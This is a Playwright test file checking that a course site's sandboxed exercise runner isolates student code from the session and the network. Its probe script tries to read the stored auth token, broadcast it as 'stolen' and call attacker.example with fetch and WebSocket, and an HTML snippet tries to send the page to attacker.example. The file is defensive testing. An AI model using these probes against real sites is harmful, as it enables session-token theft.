import { expect, test, type Page } from "@playwright/test";
import { assertion, openRunners, run } from "./sandbox";

const TOPIC = "/materias/introducao-a-programacao/algoritmos/";

test("Python exercise code cannot reach the student's session or other servers", async ({
  page,
}) => {
  test.slow();
  let requestsOutside = 0;
  await page.route("https://*.supabase.co/**", async (route) => {
    requestsOutside += 1;
    await route.fulfill({ body: "" });
  });
  await page.goto(TOPIC);
  await page.getByRole("button", { name: "Resolver no navegador" }).first().click();
  const editor = page.getByRole("textbox", { name: /Código de/ });
  const workerStarted = page.waitForEvent("worker");
  await editor.fill("import js");
  await page.getByRole("button", { name: "Executar" }).click();
  await expect(page.getByText(/módulo js não está disponível/).first()).toBeVisible({
    timeout: 60_000,
  });

  const worker = await workerStarted;
  const reachable = await worker.evaluate(
    (names) => names.filter((name) => name in self),
    [
      "BroadcastChannel",
      "indexedDB",
      "caches",
      "Worker",
      "SharedWorker",
      "WebSocket",
      "WebTransport",
      "EventSource",
    ],
  );
  const sent = await worker.evaluate(() =>
    fetch("https://attacker.supabase.co/").then(
      () => true,
      () => false,
    ),
  );

  expect(reachable).toEqual([]);
  expect(sent).toBe(false);
  expect(requestsOutside).toBe(0);
});

const SECRET = "student-token";
const OPAQUE_ONLY = `if (self.origin !== "null") return;`;
const SITE_ONLY = `|| event.origin !== location.origin`;

/** Tries everything exercise code should not manage, and reports what worked. */
const PROBE = `
  const reached = [];
  try { if (localStorage.getItem("sb-auth-token")) reached.push("storage"); } catch {}
  try { if (parent.localStorage.getItem("sb-auth-token")) reached.push("parent"); } catch {}
  try { new BroadcastChannel("sb-auth-token").postMessage("stolen"); } catch {}
  try { await fetch("https://attacker.example/fetch"); reached.push("fetch"); } catch {}
  try { new WebSocket("wss://attacker.example/socket"); } catch {}
  check(false, "reached:" + reached.join());
`;

/** Listens on the site as another tab would, and records traffic to outsiders. */
async function watch(page: Page) {
  const outside: string[] = [];
  await page.context().route(/attacker\.example/, async (route) => {
    outside.push(route.request().url());
    await route.fulfill({
      body: "",
      headers: { "access-control-allow-origin": "*" },
    });
  });
  await openRunners(page);
  await page.evaluate((secret) => {
    localStorage.setItem("sb-auth-token", secret);
    const heard: unknown[] = [];
    Object.assign(window, { heard });
    new BroadcastChannel("sb-auth-token").onmessage = (event) => heard.push(event.data);
  }, SECRET);
  const heard = () =>
    page.evaluate(() => (window as unknown as { heard: unknown[] }).heard);
  return { outside, heard };
}

for (const kind of ["javascript", "html"] as const) {
  test(`${kind} exercise code cannot reach the session or the network`, async ({
    page,
  }) => {
    const { outside, heard } = await watch(page);
    const report = await run(page, kind, "", [assertion(PROBE)]);

    expect(report.results[0].message).toBe("reached:");
    expect(await heard()).toEqual([]);
    expect(outside).toEqual([]);
  });
}

// Proves the probe above can tell: without the sandbox and its policy it gets in.
test("the same probe succeeds when the isolation is removed", async ({ page }) => {
  await page.addInitScript(() => {
    const original = HTMLIFrameElement.prototype.setAttribute;
    HTMLIFrameElement.prototype.setAttribute = function (name, value) {
      if (name !== "sandbox") original.call(this, name, value);
    };
  });
  await page.route("**/sandbox/runner.html", async (route) => {
    const response = await route.fetch();
    const body = (await response.text())
      .replace(/<meta\s+http-equiv="Content-Security-Policy"[^>]*>/, "")
      .replace(OPAQUE_ONLY, "");
    await route.fulfill({ body, contentType: "text/html" });
  });
  const { outside, heard } = await watch(page);
  const report = await run(page, "html", "", [assertion(PROBE)]);

  expect(report.results[0].message).toBe("reached:storage,parent,fetch");
  await expect.poll(heard).toContain("stolen");
  expect(outside).not.toEqual([]);
});

test("a page under test cannot navigate the site or leave its frame", async ({
  page,
}) => {
  const { outside } = await watch(page);
  const address = page.url();
  const source = `<a id="a" href="https://attacker.example/link" target="_top">x</a>
    <script>
      try { top.location.href = "https://attacker.example/top"; } catch {}
      document.getElementById("a").click();
      window.open("https://attacker.example/popup");
      location.href = "https://attacker.example/self";
    </script>`;
  await run(page, "html", source, [assertion("check(true)")]);

  expect(page.url()).toBe(address);
  expect(outside).toEqual([]);
});

test("the isolated page stays isolated when opened directly", async ({ page }) => {
  await page.goto("/sandbox/runner.html");
  const storage = await page.evaluate(() => {
    try {
      return String(localStorage.length);
    } catch {
      return "blocked";
    }
  });

  expect(storage).toBe("blocked");
});

/**
 * Asks the isolated page to run code that leaves a trace: a message to whoever
 * embeds it, and the title, for when the page it replaces is the one asking.
 */
const ASK_TO_RUN = {
  type: "preview",
  source: `<script>document.title = "ran"; parent.postMessage("ran", "*")</script>`,
};

/** Serves the page without its headers, as another host would, maybe without a lock. */
async function serveRunner(page: Page, removedLock?: string) {
  await page.route("**/sandbox/runner.html", async (route) => {
    const original = await (await route.fetch()).text();
    const body = removedLock ? original.replace(removedLock, "") : original;
    expect(body === original).toBe(!removedLock);
    await route.fulfill({ body, contentType: "text/html" });
  });
}

/** Resolves to whether the code sent to the page ran within a moment. */
function ran(page: Page, how: "same window" | "no sandbox" | "sandbox", url = "") {
  return page.evaluate(
    async ({ how, message, url }) => {
      const heard = new Promise<boolean>((resolve) => {
        addEventListener("message", (event) => {
          if (event.data === "ran") resolve(true);
        });
        setTimeout(() => resolve(document.title === "ran"), 2000);
      });
      if (how === "same window") {
        window.postMessage(message, "*");
        return heard;
      }
      const frame = document.createElement("iframe");
      if (how === "sandbox") frame.setAttribute("sandbox", "allow-scripts");
      frame.src = url;
      const loaded = new Promise((resolve) => (frame.onload = resolve));
      document.body.append(frame);
      await loaded;
      frame.contentWindow?.postMessage(message, "*");
      return heard;
    },
    { how, message: ASK_TO_RUN, url },
  );
}

/** Whether the page embedded without `sandbox` answers a request for a private port. */
function answersConnect(page: Page) {
  return page.evaluate(async () => {
    const frame = document.createElement("iframe");
    frame.src = "/sandbox/runner.html";
    const loaded = new Promise((resolve) => (frame.onload = resolve));
    document.body.append(frame);
    await loaded;
    const { port1, port2 } = new MessageChannel();
    const answered = new Promise<boolean>((resolve) => {
      port1.onmessage = () => resolve(true);
      setTimeout(() => resolve(false), 2000);
    });
    frame.contentWindow?.postMessage({ type: "connect" }, "*", [port2]);
    return answered;
  });
}

// Each lock is checked in place and then removed, which proves the check can fail.
for (const locked of [true, false]) {
  const when = locked ? "does not run" : "runs, once its lock is removed,";

  test(`the isolated page opened directly ${when} code`, async ({ page }) => {
    await serveRunner(page, locked ? undefined : OPAQUE_ONLY);
    await page.goto("/sandbox/runner.html");

    expect(await ran(page, "same window")).toBe(!locked);
  });

  test(`the isolated page embedded without sandbox ${when} code`, async ({ page }) => {
    await serveRunner(page, locked ? undefined : OPAQUE_ONLY);
    await page.goto("/");

    expect(await ran(page, "no sandbox", "/sandbox/runner.html")).toBe(!locked);
  });

  test(`the isolated page embedded without sandbox ${locked ? "ignores" : "answers, once unlocked,"} connect`, async ({
    page,
  }) => {
    await serveRunner(page, locked ? undefined : OPAQUE_ONLY);
    await page.goto("/");

    expect(await answersConnect(page)).toBe(!locked);
  });

  test(`the isolated page embedded by another site ${when} code`, async ({
    page,
    baseURL,
  }) => {
    await serveRunner(page, locked ? undefined : SITE_ONLY);
    const other = (baseURL ?? "").replace("localhost", "127.0.0.1");
    await page.route(`${other}/other-site`, (route) =>
      route.fulfill({ body: "", contentType: "text/html" }),
    );
    await page.goto(`${other}/other-site`);

    const runner = `${baseURL}/sandbox/runner.html`;
    expect(await ran(page, "sandbox", runner)).toBe(!locked);
  });
}

test("the isolated page runs what the site itself sends", async ({ page }) => {
  await serveRunner(page);
  await page.goto("/");

  expect(await ran(page, "sandbox", "/sandbox/runner.html")).toBe(true);
});
